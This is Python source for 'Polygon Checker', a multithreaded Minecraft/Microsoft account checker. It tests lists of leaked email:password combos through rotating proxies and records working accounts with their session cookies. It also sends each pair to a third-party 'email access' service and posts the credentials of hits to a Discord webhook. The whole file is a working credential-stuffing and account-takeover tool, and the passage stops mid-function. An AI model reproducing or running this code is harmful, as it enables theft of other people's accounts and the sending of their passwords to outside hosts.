# Import sys and os first - needed for error handling if other imports fail
import sys
import os

# Default flags for optional deps; overwritten if imports succeed
PIL_AVAILABLE = False

# Wrap imports in try-except to catch import errors
try:
    import requests, re, time, threading, random, urllib3, json, concurrent.futures, warnings, uuid, socket, socks, string, ctypes, platform, atexit
    from datetime import datetime, timezone
    from colorama import Fore
    from urllib.parse import urlparse, parse_qs
    from io import StringIO, BytesIO
    from http.cookiejar import MozillaCookieJar
    from minecraft.networking.connection import Connection
    import webbrowser
    from minecraft.authentication import AuthenticationToken, Profile
    from minecraft.networking.packets import clientbound
    from minecraft.exceptions import LoginDisconnect
    from PyQt5.QtWidgets import (QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout, 
                                 QPushButton, QLabel, QLineEdit, QFileDialog, QTableWidget, 
                                 QTableWidgetItem, QProgressBar, QComboBox, QCheckBox,
                                 QTabWidget, QGroupBox, QSpinBox, QMessageBox)
    from PyQt5.QtCore import Qt, QTimer
    from PyQt5.QtGui import QFont, QColor, QPalette, QPixmap
    try:
        from PIL import Image
        PIL_AVAILABLE = True
    except ImportError:
        PIL_AVAILABLE = False
    IMPORTS_SUCCESSFUL = True
except ImportError as import_error:
    IMPORTS_SUCCESSFUL = False
    IMPORT_ERROR = import_error
    # Set minimal imports for error reporting
    import traceback

# Version constant
CURRENT_VERSION = "1.0.0"
VERSION_CHECK_URL = "https://polyweb.pages.dev/version.json"

# Polygon logo path (local file) - will be set after get_base_dir is defined
POLYGON_LOGO_PATH = None

def get_base_dir():
    """Get the directory where the script/exe is located."""
    if hasattr(sys, "frozen"):  # Nuitka may set this in some modes
        return os.path.dirname(sys.executable)
    else:
        # For Nuitka onefile & standalone, sys.argv[0] points to the exe
        return os.path.dirname(os.path.abspath(sys.argv[0]))

# Initialize POLYGON_LOGO_PATH after get_base_dir is defined
POLYGON_LOGO_PATH = os.path.join(get_base_dir(), "polygon_logo.png")

def create_dark_palette():
    """Return a palette that enforces the dark green theme across platforms."""
    palette = QPalette()
    palette.setColor(QPalette.Window, QColor("#032c22"))
    palette.setColor(QPalette.WindowText, QColor("#d1fae5"))
    palette.setColor(QPalette.Base, QColor("#022c22"))
    palette.setColor(QPalette.AlternateBase, QColor("#033329"))
    palette.setColor(QPalette.ToolTipBase, QColor("#065f46"))
    palette.setColor(QPalette.ToolTipText, QColor("#f0fdf4"))
    palette.setColor(QPalette.Text, QColor("#d1fae5"))
    palette.setColor(QPalette.Button, QColor("#065f46"))
    palette.setColor(QPalette.ButtonText, QColor("#e2fced"))
    palette.setColor(QPalette.BrightText, QColor("#ffffff"))
    palette.setColor(QPalette.Highlight, QColor("#047857"))
    palette.setColor(QPalette.HighlightedText, QColor("#ffffff"))
    palette.setColor(QPalette.Disabled, QPalette.Text, QColor("#64748b"))
    palette.setColor(QPalette.Disabled, QPalette.WindowText, QColor("#64748b"))
    palette.setColor(QPalette.Disabled, QPalette.ButtonText, QColor("#64748b"))
    palette.setColor(QPalette.PlaceholderText, QColor("#6b7280"))
    return palette

def image_to_ascii(image_path_or_url, width=40):
    """Load image from file path or URL and convert to ASCII art."""
    if not PIL_AVAILABLE:
        return None
    
    try:
        # Check if it's a URL or local file path
        if image_path_or_url.startswith(('http://', 'https://')):
            # Download image from URL
            response = requests.get(image_path_or_url, timeout=5)
            if response.status_code != 200:
                return None
            img = Image.open(BytesIO(response.content))
        else:
            # Load image from local file
            if not os.path.exists(image_path_or_url):
                return None
            img = Image.open(image_path_or_url)
        
        # Handle animated GIFs - get first frame
        if hasattr(img, 'is_animated') and img.is_animated:
            img.seek(0)
        
        # Convert to RGB if needed (handles GIF, PNG, etc.)
        if img.mode == 'RGBA':
            # Create white background for transparency
            background = Image.new('RGB', img.size, (255, 255, 255))
            background.paste(img, mask=img.split()[-1])  # Use alpha channel as mask
            img = background
        elif img.mode != 'RGB':
            img = img.convert('RGB')
        
        # Resize image
        aspect_ratio = img.height / img.width
        new_height = int(width * aspect_ratio)
        img = img.resize((width, new_height), Image.Resampling.LANCZOS)
        
        # Convert to grayscale
        img = img.convert('L')
        
        # ASCII characters from darkest to lightest
        ascii_chars = "@%#*+=-:. "
        
        # Convert pixels to ASCII
        ascii_art = []
        pixels = img.getdata()
        for i in range(0, len(pixels), width):
            row = pixels[i:i+width]
            ascii_row = ''.join([ascii_chars[min(pixel // (256 // len(ascii_chars)), len(ascii_chars)-1)] for pixel in row])
            ascii_art.append(ascii_row)
        
        return '\n'.join(ascii_art)
    except Exception as e:
        return None

def get_logo():
    """Get the logo with Polygon icon as ASCII art."""
    # Get ASCII art of Polygon logo
    polygon_ascii = image_to_ascii(POLYGON_LOGO_PATH, width=40)
    
    # Base logo with ASCII art
    base_logo = Fore.GREEN + """
▀███▀▀▀██▄  ▄▄█▀▀██▄ ▀████▀   ▀███▀   ▀██▀ ▄▄█▀▀▀█▄█  ▄▄█▀▀██▄ ▀███▄   ▀███▀
 ██   ▀██▄██▀    ▀██▄ ██       ███   ▄█ ▄██▀     ▀█▄██▀    ▀██▄ ███▄    █ 
 ██   ▄████▀      ▀██ ██        ███ ▄█  ██▀       ▀██▀      ▀██ █ ███   █  
 ███████ ██        ██ ██         ████   ██         ██        ██ █  ▀██▄ █  
 ██      ██▄      ▄██ ██     ▄    ██    ██▄    ▀█████▄      ▄██ █   ▀██▄█  
 ██      ▀██▄    ▄██▀ ██    ▄█    ██    ▀██▄     ██▀██▄    ▄██▀ █     ███  
▄████▄      ▀▀████▀▀ ██████████  ▄████▄    ▀▀███████  ▀▀████▀▀ ▄███▄    ██
   ╔════════════════════════════════════════════════════════════════╗"""
    
    # Add Polygon logo ASCII art or fallback text
    if polygon_ascii:
        # Center the ASCII art
        ascii_lines = polygon_ascii.split('\n')
        max_width = max(len(line) for line in ascii_lines) if ascii_lines else 0
        centered_ascii = '\n'.join([line.center(60) for line in ascii_lines])
        logo_content = base_logo + "\n" + Fore.GREEN + centered_ascii
    else:
        # Fallback to text if image conversion fails
        logo_content = base_logo + "\n" + Fore.GREEN + "      ║       POLYGON MINECRAFT CHECKER - V1.0 | POLYGON         ║"
    
    logo_content += Fore.GREEN + "\n   ╚════════════════════════════════════════════════════════════════╝" + Fore.RESET
    
    return logo_content

# Initialize logo
logo = get_logo()

sFTTag_url = "https://login.live.com/oauth20_authorize.srf?client_id=00000000402B5328&redirect_uri=https://login.live.com/oauth20_desktop.srf&scope=service::user.auth.xboxlive.com::MBI_SSL&display=touch&response_type=token&locale=en"
Combos = []
proxylist = []
fname = ""
hits, bad, twofa, cpm, cpm1, errors, retries, checked, vm, sfa, mfa, maxretries, xgp, xgpu, other = 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 5, 0, 0, 0
donut_banned, donut_unbanned = 0, 0
urllib3.disable_warnings()
warnings.filterwarnings("ignore")
thread_count = 100
proxytype = "'4'"
is_checking = False
checking_lock = threading.Lock()
total_combos = 0
results_list = []  # Store results for UI display
results_lock = threading.Lock()  # Thread-safe access to results
processed_accounts = set()  # Track processed accounts to prevent duplicates
processed_lock = threading.Lock()  # Lock for processed_accounts
file_streams = {}
file_streams_lock = threading.Lock()

def sleep_with_backoff(base=2.0, cap=10.0):
    """Sleep with a dynamic delay based on current retry pressure."""
    try:
        dynamic = base + (retries * 0.1)
    except NameError:
        dynamic = base
    time.sleep(min(dynamic, cap))

def append_to_file(file_path, data):
    """Append data to a file using shared handles to reduce I/O overhead."""
    ensure_file_dir(file_path)
    with file_streams_lock:
        entry = file_streams.get(file_path)
        if not entry:
            entry = {
                "handle": open(file_path, 'a', encoding='utf-8'),
                "lock": threading.Lock()
            }
            file_streams[file_path] = entry
        handle = entry["handle"]
        lock = entry["lock"]
    with lock:
        handle.write(data)
        handle.flush()

def _close_file_streams():
    with file_streams_lock:
        for entry in file_streams.values():
            try:
                entry["handle"].close()
            except Exception:
                pass
        file_streams.clear()

atexit.register(_close_file_streams)

def _should_ignore_pycraft_exception(exc):
    if isinstance(exc, ValueError) and "closed file" in str(exc):
        return True
    if isinstance(exc, LoginDisconnect):
        return True
    return False

_original_thread_excepthook = threading.excepthook


def _thread_excepthook(args):
    # pyCraft's background threads are noisy; silence them completely
    if args.thread and args.thread.name == "Networking Thread":
        return
    exc = args.exc_value
    if _should_ignore_pycraft_exception(exc):
        return
    _original_thread_excepthook(args)


threading.excepthook = _thread_excepthook

def make_pycraft_handler(context_label):
    def handler(exc, exc_info):
        if _should_ignore_pycraft_exception(exc):
            return
        try:
            print(f"[{context_label}] pyCraft warning: {exc}")
        except Exception:
            pass
    return handler

class InvalidAccount:
    """Simple class to represent invalid accounts for table display"""
    def __init__(self, email, password, reason="INVALID"):
        self.email = email
        self.password = password
        self.name = "N/A"
        self.capes = "N/A"
        self.uuid = None
        self.token = None
        self.type = "N/A"
        self.session = None
        self.hypixl = "N/A"
        self.level = None
        self.firstlogin = None
        self.lastlogin = None
        self.cape = "N/A"
        self.access = "N/A"
        self.sbcoins = None
        self.bwstars = None
        self.banned = "Unknown"
        self.namechanged = "N/A"
        self.lastchanged = "N/A"
        self.reason = reason  # Store the reason for invalidity

# PyQt5 Application will be initialized in main

class Config:
    def __init__(self):
        self.data = {}

    def set(self, key, value):
        self.data[key] = value

    def get(self, key):
        return self.data.get(key)

config = Config()

class Capture:
    def __init__(self, email, password, name, capes, uuid, token, type, session):
        self.email = email
        self.password = password
        self.name = name
        self.capes = capes
        self.uuid = uuid
        self.token = token
        self.type = type
        self.session = session
        self.hypixl = None
        self.level = None
        self.firstlogin = None
        self.lastlogin = None
        self.cape = None
        self.access = None
        self.sbcoins = None
        self.bwstars = None
        self.banned = None
        self.namechanged = None
        self.lastchanged = None
        self.donut_status = None
        self.donut_reason = None
        self.donut_time = None
        self.donut_banid = None
        self.donut_money = None
        self.donut_playtime = None
        self.donut_kills = None
        self.donut_deaths = None
        self.donut_shards = None
        self.donut_level = None
        self.donut_rank = None

    def builder(self):
        message = f"Email: {self.email}\nPassword: {self.password}\nName: {self.name}\nCapes: {self.capes}\nAccount Type: {self.type}"
        if self.hypixl: message += f"\nHypixel: {self.hypixl}"
        if self.level: message += f"\nHypixel Level: {self.level}"
        if self.firstlogin: message += f"\nFirst Hypixel Login: {self.firstlogin}"
        if self.lastlogin: message += f"\nLast Hypixel Login: {self.lastlogin}"
        if self.cape: message += f"\nOptifine Cape: {self.cape}"
        if self.access: message += f"\nWorking Hotmail: {self.access}"
        if self.sbcoins: message += f"\nHypixel Skyblock Coins: {self.sbcoins}"
        if self.bwstars: message += f"\nHypixel Bedwars Stars: {self.bwstars}"
        if config.get('hypixelban'): message += f"\nHypixel Banned: {self.banned or 'Unknown'}"
        if self.namechanged: message += f"\nCan Change Name: {self.namechanged}"
        if self.lastchanged: message += f"\nLast Name Change: {self.lastchanged}"
        if self.donut_status:
            message += f"\nDonut SMP Status: {self.donut_status.title()}"
            if self.donut_reason:
                message += f"\nDonut Ban Reason: {self.donut_reason}"
            if self.donut_time:
                message += f"\nDonut Ban Time: {self.donut_time}"
            if self.donut_banid:
                message += f"\nDonut Ban ID: {self.donut_banid}"
            if any([self.donut_money, self.donut_playtime, self.donut_rank, self.donut_level, self.donut_kills, self.donut_deaths, self.donut_shards]):
                message += "\nDonut Stats:"
                if self.donut_money:
                    message += f" Money {self.donut_money}"
                if self.donut_playtime:
                    message += f" | Playtime {self.donut_playtime}"
                if self.donut_rank:
                    message += f" | Rank {self.donut_rank}"
                if self.donut_level:
                    message += f" | Level {self.donut_level}"
                if self.donut_kills:
                    message += f" | Kills {self.donut_kills}"
                if self.donut_deaths:
                    message += f" | Deaths {self.donut_deaths}"
                if self.donut_shards:
                    message += f" | Shards {self.donut_shards}"
        return message

    def notify(self):
        global errors
        try:
            # Only send webhook if webhook URL is configured
            webhook_url = config.get('webhook')
            if not webhook_url:
                return
            
            content = config.get('message')
            if not content:
                content = f"🎯 HIT: {self.name or self.email}"
            
            if config.get('ping_everyone'):
                content = f"@everyone {content}"
            
            content = content\
                .replace("<email>", self.email)\
                .replace("<password>", self.password)\
                .replace("<name>", self.name or "N/A")\
                .replace("<hypixel>", self.hypixl or "N/A")\
                .replace("<level>", self.level or "N/A")\
                .replace("<firstlogin>", self.firstlogin or "N/A")\
                .replace("<lastlogin>", self.lastlogin or "N/A")\
                .replace("<ofcape>", self.cape or "N/A")\
                .replace("<capes>", self.capes or "N/A")\
                .replace("<access>", self.access or "N/A")\
                .replace("<skyblockcoins>", self.sbcoins or "N/A")\
                .replace("<bedwarsstars>", self.bwstars or "N/A")\
                .replace("<banned>", self.banned or "Unknown")\
                .replace("<namechange>", self.namechanged or "N/A")\
                .replace("<lastchanged>", self.lastchanged or "N/A")\
                .replace("<type>", self.type or "N/A")
            if self.donut_status:
                donut_line = f"Donut SMP: {self.donut_status.title()}"
                if self.donut_reason:
                    donut_line += f" | {self.donut_reason}"
                content += f"\n{donut_line}"

            payload = {
                "content": content,
                "username": "Polygon Checker",
                "avatar_url": "https://i.ibb.co/qMMJJdqD/polygon.png"
            }

            if config.get('embed'):
                embed_color = 0x00FF00  # Green color

                def safe_val(value, fallback="Not Available"):
                    if isinstance(value, str):
                        return value if value.strip() else fallback
                    return value if value not in (None, "", "N/A") else fallback

                donut_status = "Not Checked"
                if self.donut_status:
                    donut_status = self.donut_status.title()
                    donut_stats = []
                    for label, data in [
                        ("Money", self.donut_money),
                        ("Playtime", self.donut_playtime),
                        ("Rank", self.donut_rank),
                        ("Level", self.donut_level),
                        ("Kills", self.donut_kills),
                        ("Deaths", self.donut_deaths),
                        ("Shards", self.donut_shards)
                    ]:
                        if data:
                            donut_stats.append(f"{label} {data}")
                    if donut_stats:
                        donut_status += "\n" + " | ".join(donut_stats)
                    elif donut_status.lower() == "unbanned":
                        donut_status += " (Stats not available)"

                embed_fields = []

                def add_row(field_defs):
                    for name, value in field_defs:
                        embed_fields.append({"name": name, "value": value, "inline": True})
                    embed_fields.append({"name": "\u200b", "value": "\u200b", "inline": False})

                add_row([
                    (":mailbox_with_mail: ᴍᴀɪʟ", safe_val(self.email)),
                    ("🔑 𝗣𝗔𝗦𝗦𝗪𝗢𝗥𝗗", f"||{self.password or 'N/A'}||"),
                    ("🏷️ 𝗨𝗦𝗘𝗥𝗡𝗔𝗠𝗘", safe_val(self.name))
                ])

                add_row([
                    ("🗂️ 𝗔𝗖𝗖𝗢𝗨𝗡𝗧 𝗧𝗬𝗣𝗘", safe_val(self.type)),
                    ("⭐ 𝗛𝗬𝗣𝗜𝗫𝗘𝗟 𝗟𝗘𝗩𝗘𝗟", safe_val(self.level)),
                ])

                add_row([
                    ("⭐ 𝗙𝗜𝗥𝗦𝗧 𝗟𝗢𝗚𝗜𝗡", safe_val(self.firstlogin)),
                    ("⭐ 𝗟𝗔𝗦𝗧 𝗟𝗢𝗚𝗜𝗡", safe_val(self.lastlogin)),
                    ("⭐ 𝗕𝗘𝗗𝗪𝗔𝗥𝗦 𝗦𝗧𝗔𝗥𝗦", safe_val(self.bwstars))
                ])

                add_row([
                    ("⭐ 𝗛𝗬𝗣𝗜𝗫𝗘𝗟 𝗦𝗧𝗔𝗧𝗨𝗦", safe_val(self.banned, "Not Checked")),
                    ("🧣 𝗖𝗔𝗣𝗘𝗦", safe_val(self.capes)),
                    ("🧣 𝗢𝗣𝗧𝗜𝗙𝗜𝗡𝗘 𝗖𝗔𝗣𝗘", "Yes" if self.cape and self.cape != "N/A" else "No")
                ])

                add_row([
                    ("🏷️ 𝗡𝗔𝗠𝗘 𝗖𝗛𝗔𝗡𝗚𝗘𝗔𝗕𝗟𝗘", safe_val(self.namechanged)),
                    ("🏷️ 𝗟𝗔𝗦𝗧 𝗡𝗔𝗠𝗘 𝗖𝗛𝗔𝗡𝗚𝗘", safe_val(self.lastchanged)),
                    ("🍩 𝗗𝗢𝗡𝗨𝗧𝗦𝗠𝗣 𝗦𝗧𝗔𝗧𝗨𝗦", donut_status)
                ])

                if embed_fields and embed_fields[-1]["name"] == "\u200b":
                    embed_fields.pop()
                embed_fields.append({"name": "📄 Cᴏᴍʙᴏ", "value": f"||{self.email}:{self.password}||", "inline": False})

                payload = {
                    "username": "Polygon Checker",
                    "avatar_url": "https://i.ibb.co/qMMJJdqD/polygon.png",
                    "embeds": [
                        {
                            "author": {
                                "name": "𝗣𝗼𝗹𝘆𝗴𝗼𝗻 𝗖𝗵𝗲𝗰𝗸𝗲𝗿", 
                                "icon_url": "https://i.ibb.co/qMMJJdqD/polygon.png"
                            },
                            "title": f"🎯 HIT: {self.name}",
                            "color": embed_color,
                            "fields": embed_fields,
                            "thumbnail": {"url": f"https://mc-heads.net/body/{self.uuid}/right" if self.uuid else f"https://mc-heads.net/avatar/{self.name}"},
                            "footer": {
                                "text": f"𝗣𝗼𝗹𝘆𝗴𝗼𝗻 𝗖𝗵𝗲𝗰𝗸𝗲𝗿 • {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", 
                                "icon_url": "https://i.ibb.co/qMMJJdqD/polygon.png"
                            },
                            "timestamp": datetime.now(timezone.utc).isoformat()
                        }
                    ]
                }
                
                if config.get('ping_everyone'):
                    payload["content"] = "@everyone"

            requests.post(webhook_url, json=payload, headers={"Content-Type": "application/json"})
        except Exception as e:
            errors += 1
            # Only print webhook error if webhook is actually configured
            if config.get('webhook'):
                print(f"Webhook error: {e}")

    def hypixel(self):
        global errors
        capture_enabled = any([
            config.get('hypixelname'),
            config.get('hypixellevel'),
            config.get('hypixelfirstlogin'),
            config.get('hypixellastlogin'),
            config.get('hypixelsbcoins'),
            config.get('hypixelbwstars'),
            config.get('hypixelban')
        ])
        if not capture_enabled:
            if not self.hypixl:
                self.hypixl = self.name
            return
        try:
            # Fetch basic Hypixel stats when enabled
            try:
                tx = requests.get('https://plancke.io/hypixel/player/stats/'+self.name, 
                                 proxies=get_proxy(), 
                                 headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0'}, 
                                 verify=False, 
                                 timeout=3).text  # Reduced timeout to prevent slowdown
                
                # Try to get Hypixel name - multiple regex patterns to handle different HTML structures
                try:
                    # Pattern 1: og:description meta tag
                    match = re.search(r'<meta\s+property=["\']og:description["\']\s+content=["\']([^"\']+)["\']', tx, re.IGNORECASE)
                    if match:
                        desc = match.group(1)
                        # Extract player name from description (usually "PlayerName - Level X")
                        name_match = re.search(r'^([^-]+?)(?:\s*-\s*Level)', desc)
                        if name_match:
                            self.hypixl = name_match.group(1).strip()
                    # Pattern 2: Try alternative meta tag format
                    if not self.hypixl:
                        match = re.search(r'content=["\']([^"\']*?)\s*-\s*Level\s*\d+', tx, re.IGNORECASE)
                        if match:
                            self.hypixl = match.group(1).strip()
                    # Pattern 3: Try title tag
                    if not self.hypixl:
                        match = re.search(r'<title>([^<]+?)\s*-\s*Hypixel', tx, re.IGNORECASE)
                        if match:
                            self.hypixl = match.group(1).strip()
                    # If still not found, use the Minecraft name as Hypixel name
                    if not self.hypixl:
                        self.hypixl = self.name
                except Exception as e:
                    # Fallback to Minecraft name if regex fails
                    self.hypixl = self.name
                
                # Try to get level - multiple patterns
                try:
                    # Pattern 1: Standard format
                    match = re.search(r'Level[:\s]*</b>\s*(\d+)', tx, re.IGNORECASE)
                    if match:
                        self.level = match.group(1)
                    # Pattern 2: Alternative format
                    if not self.level:
                        match = re.search(r'Level[:\s]*(\d+)', tx, re.IGNORECASE)
                        if match:
                            self.level = match.group(1)
                    # Pattern 3: From og:description
                    if not self.level:
                        match = re.search(r'Level\s+(\d+)', tx, re.IGNORECASE)
                        if match:
                            self.level = match.group(1)
                except:
                    pass
                
                # Only fetch these if config enabled
                if config.get('hypixelfirstlogin'):
                    try:
                        match = re.search('(?<=<b>First login: </b>).+?(?=<br/><b>)', tx)
                        if match:
                            self.firstlogin = match.group()
                    except:
                        pass
                if config.get('hypixellastlogin'):
                    try:
                        match = re.search('(?<=<b>Last login: </b>).+?(?=<br/>)', tx)
                        if match:
                            self.lastlogin = match.group()
                    except:
                        pass
                if config.get('hypixelbwstars'):
                    try:
                        match = re.search('(?<=<li><b>Level:</b> ).+?(?=</li>)', tx)
                        if match:
                            self.bwstars = match.group()
                    except:
                        pass
            except Exception as e:
                pass  # Silently fail if plancke.io is unavailable
            
            # Fetch Skyblock coins if config enabled
            if config.get('hypixelsbcoins'):
                try:
                    req = requests.get("https://sky.shiiyu.moe/stats/"+self.name, proxies=get_proxy(), verify=False, timeout=10)
                    match = re.search('(?<= Networth: ).+?(?=\n)', req.text)
                    if match:
                        self.sbcoins = match.group()
                except:
                    pass
        except Exception:
            errors += 1

    def optifine(self):
        if config.get('optifinecape'):
            try:
                txt = requests.get(f'http://s.optifine.net/capes/{self.name}.png', proxies=get_proxy(), verify=False).text
                self.cape = "No" if "Not found" in txt else "Yes"
            except Exception:
                self.cape = "Unknown"

    def full_access(self):
        global mfa, sfa
        if config.get('access'):
            try:
                out = json.loads(requests.get(f"https://email.avine.tools/check?email={self.email}&password={self.password}", verify=False).text)
                if out["Success"] == 1:
                    self.access = "True"
                    mfa += 1
                    mfa_file = os.path.join(get_results_dir(), fname, "MFA.txt")
                    ensure_file_dir(mfa_file)
                    append_to_file(mfa_file, f"{self.email}:{self.password}\n")
                    
                    # ADDED: Send webhook for MFA accounts
                    if config.get('webhook') and config.get('webhook_nfa'):
                        send_nfa_webhook(self.email, self.password, "MFA (Email Access)")
                        
                else:
                    sfa += 1
                    self.access = "False"
                    sfa_file = os.path.join(get_results_dir(), fname, "SFA.txt")
                    ensure_file_dir(sfa_file)
                    append_to_file(sfa_file, f"{self.email}:{self.password}\n")
                    
                    # ADDED: Send webhook for SFA accounts
                    if config.get('webhook') and config.get('webhook_nfa'):
                        send_nfa_webhook(self.email, self.password, "SFA (No Email Access)")
                        
            except Exception:
                self.access = "Unknown"

    def namechange(self):
        global retries
        if config.get('namechange') or config.get('lastchanged'):
            tries = 0
            while tries < maxretries:
                try:
                    check = self.session.get('https://api.minecraftservices.com/minecraft/profile/namechange', headers={'Authorization': f'Bearer {self.token}'})
                    if check.status_code == 200:
                        try:
                            data = check.json()
                            if config.get('namechange'):
                                self.namechanged = str(data.get('nameChangeAllowed', 'N/A'))
                            if config.get('lastchanged'):
                                created_at = data.get('createdAt')
                                if created_at:
                                    try:
                                        given_date = datetime.strptime(created_at, "%Y-%m-%dT%H:%M:%S.%fZ")
                                    except ValueError:
                                        given_date = datetime.strptime(created_at, "%Y-%m-%dT%H:%M:%SZ")
                                    given_date = given_date.replace(tzinfo=timezone.utc)
                                    formatted = given_date.strftime("%m/%d/%Y")
                                    current_date = datetime.now(timezone.utc)
                                    difference = current_date - given_date
                                    years = difference.days // 365
                                    months = (difference.days % 365) // 30
                                    days = difference.days
                                    if years > 0:
                                        self.lastchanged = f"{years} {'year' if years == 1 else 'years'} - {formatted} - {created_at}"
                                    elif months > 0:
                                        self.lastchanged = f"{months} {'month' if months == 1 else 'months'} - {formatted} - {created_at}"
                                    else:
                                        self.lastchanged = f"{days} {'day' if days == 1 else 'days'} - {formatted} - {created_at}"
                                    break
                        except:
                            pass
                    if check.status_code == 429:
                        if len(proxylist) < 5: time.sleep(3)
                except Exception:
                    pass
                tries += 1
                retries += 1

    def save_cookies(self, type):
        cfname = os.path.join(get_results_dir(), fname, 'Cookies')
        if not os.path.exists(cfname):
            os.makedirs(cfname, exist_ok=True)
        bfname = os.path.join(cfname, type)
        if not os.path.exists(bfname):
            os.makedirs(bfname, exist_ok=True)
        cookie_file_path = os.path.join(bfname, f'{self.name}.txt')
        jar = MozillaCookieJar(cookie_file_path)
        for cookie in self.session.cookies:
            jar.set_cookie(cookie)
        jar.save(ignore_discard=True)
        with open(cookie_file_path, 'r') as file:
            lines = file.readlines()
        lines = lines[3:]
        while lines and lines[0].strip() == '':
            lines.pop(0)
        with open(cookie_file_path, 'w') as file:
            file.writelines(lines)

    def ban(self, session):
        global errors
        if config.get('hypixelban'):
            auth_token = AuthenticationToken(username=self.name, access_token=self.token, client_token=uuid.uuid4().hex)
            auth_token.profile = Profile(id_=self.uuid, name=self.name)
            tries = 0
            errors_file = os.path.join(get_results_dir(), fname, "Errors.txt")
            banned_file = os.path.join(get_results_dir(), fname, "Banned.txt")
            unbanned_file = os.path.join(get_results_dir(), fname, "Unbanned.txt")
            while tries < maxretries:
                try:
                    token_check = session.get('https://api.minecraftservices.com/minecraft/profile', headers={'Authorization': f'Bearer {self.token}'})
                    if token_check.status_code != 200:
                        errors += 1
                        append_to_file(errors_file, f"Invalid token for {self.email} before ban check: {token_check.status_code}\n")
                        break
                    connection = Connection("alpha.hypixel.net", 25565, auth_token=auth_token, initial_version=47, allowed_versions={"1.8", 47})
                    connection.exception_handler = make_pycraft_handler("Hypixel Ban Check")
                    @connection.listener(clientbound.login.DisconnectPacket, early=True)
                    def login_disconnect(packet):
                        data = json.loads(str(packet.json_data))
                        if "Suspicious activity" in str(data):
                            self.banned = f"[Permanently] Suspicious activity has been detected on your account. Ban ID: {data['extra'][6]['text'].strip()}"
                            append_to_file(banned_file, f"{self.email}:{self.password}\n")
                            self.save_cookies('Banned')
                        elif "temporarily banned" in str(data):
                            self.banned = f"[{data['extra'][1]['text']}] {data['extra'][4]['text'].strip()} Ban ID: {data['extra'][8]['text'].strip()}"
                            append_to_file(banned_file, f"{self.email}:{self.password}\n")
                            self.save_cookies('Banned')
                        elif "You are permanently banned from this server!" in str(data):
                            self.banned = f"[Permanently] {data['extra'][2]['text'].strip()} Ban ID: {data['extra'][6]['text'].strip()}"
                            append_to_file(banned_file, f"{self.email}:{self.password}\n")
                            self.save_cookies('Banned')
                        elif "The Hypixel Alpha server is currently closed!" in str(data):
                            self.banned = "False"
                            append_to_file(unbanned_file, f"{self.email}:{self.password}\n")
                            self.save_cookies('Unbanned')
                        elif "Failed cloning your SkyBlock data" in str(data):
                            self.banned = "False"
                            append_to_file(unbanned_file, f"{self.email}:{self.password}\n")
                            self.save_cookies('Unbanned')
                        else:
                            self.banned = ''.join(item["text"] for item in data["extra"])
                            append_to_file(banned_file, f"{self.email}:{self.password}\n")
                            self.save_cookies('Banned')
                    @connection.listener(clientbound.play.JoinGamePacket, early=True)
                    def joined_server(packet):
                        if self.banned is None:
                            self.banned = "False"
                            append_to_file(unbanned_file, f"{self.email}:{self.password}\n")
                            self.save_cookies('Unbanned')
                    try:
                        if len(proxylist) > 0 and proxytype != "'4'":
                            proxy = random.choice(proxylist)
                            if '@' in proxy:
                                atsplit = proxy.split('@')
                                socks.set_default_proxy(socks.SOCKS5, addr=atsplit[1].split(':')[0], port=int(atsplit[1].split(':')[1]), username=atsplit[0].split(':')[0], password=atsplit[0].split(':')[1])
                            else:
                                ip_port = proxy.split(':')
                                socks.set_default_proxy(socks.SOCKS5, addr=ip_port[0], port=int(ip_port[1]))
                            socket.socket = socks.socksocket
                        original_stderr = sys.stderr
                        sys.stderr = StringIO()
                        try:
                            connection.connect()
                            c = 0
                            while self.banned is None and c < 1000:
                                time.sleep(.01)
                                c += 1
                            connection.disconnect()
                        finally:
                            sys.stderr = original_stderr
                    except LoginDisconnect as e:
                        errors += 1
                        append_to_file(errors_file, f"LoginDisconnect for {self.email}: {str(e)}\n")
                    except Exception as e:
                        errors += 1
                        append_to_file(errors_file, f"Error in ban check for {self.email}: {str(e)}\n")
                except Exception as e:
                    errors += 1
                    append_to_file(errors_file, f"General error in ban check for {self.email}: {str(e)}\n")
                if self.banned is not None:
                    break
                tries += 1
                time.sleep(2)

    def donut_check(self):
        """Check DonutSMP ban status and gather stats."""
        global donut_banned, donut_unbanned

        if not config.get('donutcheck'):
            return
        if not self.token or not self.uuid or not self.name:
            return

        def _ensure_json(payload):
            if payload is None:
                return None
            if isinstance(payload, dict):
                return payload
            if isinstance(payload, str):
                try:
                    return json.loads(payload)
                except Exception:
                    pass
            try:
                return json.loads(str(payload))
            except Exception:
                return None

        def _flatten_text(component):
            texts = []
            if component is None:
                return texts
            if isinstance(component, dict):
                if component.get("text"):
                    texts.append(str(component["text"]))
                if "extra" in component and component["extra"]:
                    for item in component["extra"]:
                        texts.extend(_flatten_text(item))
            elif isinstance(component, list):
                for item in component:
                    texts.extend(_flatten_text(item))
            elif isinstance(component, str):
                texts.append(component)
            return texts

        def _clean_text(raw_text):
            if not raw_text:
                return ""
            text = re.sub(r"§.", "", raw_text)
            text = re.sub(r"&.", "", text)
            text = re.sub(r"(?:https?://)?(?:www\.)?discord\.[a-z]+/\S+", "", text, flags=re.IGNORECASE)
            text = re.sub(r"discord\.gg/\S+", "", text, flags=re.IGNORECASE)
            text = re.sub(r"\n", " ", text)
            text = re.sub(r"\r", " ", text)
            text = re.sub(r"\s+", " ", text)
            return text.strip()

        def _apply_stat_patterns(source_text):
            if not source_text:
                return
            money_match = re.search(r"(?:Money|Balance|Coins?)[:\\s]*\\$?([0-9.,]+)", source_text, re.IGNORECASE)
            playtime_match = re.search(r"(?:Playtime|Time Played|Play Time)[:\\s]*([^|\\n]+)", source_text, re.IGNORECASE)
            shards_match = re.search(r"(?:Donut )?Shards?[:\\s]*([0-9.,]+)", source_text, re.IGNORECASE)
            level_match = re.search(r"Level[:\\s]*([0-9.,]+)", source_text, re.IGNORECASE)
            rank_match = re.search(r"Rank[:\\s]*([^|\\n]+)", source_text, re.IGNORECASE)
            kills_match = re.search(r"Kills?[:\\s]*([0-9.,]+)", source_text, re.IGNORECASE)
            deaths_match = re.search(r"Deaths?[:\\s]*([0-9.,]+)", source_text, re.IGNORECASE)

            if money_match and not self.donut_money:
                self.donut_money = f"${money_match.group(1).replace(' ', '')}"
            if playtime_match and not self.donut_playtime:
                self.donut_playtime = playtime_match.group(1).strip()
            if shards_match and not self.donut_shards:
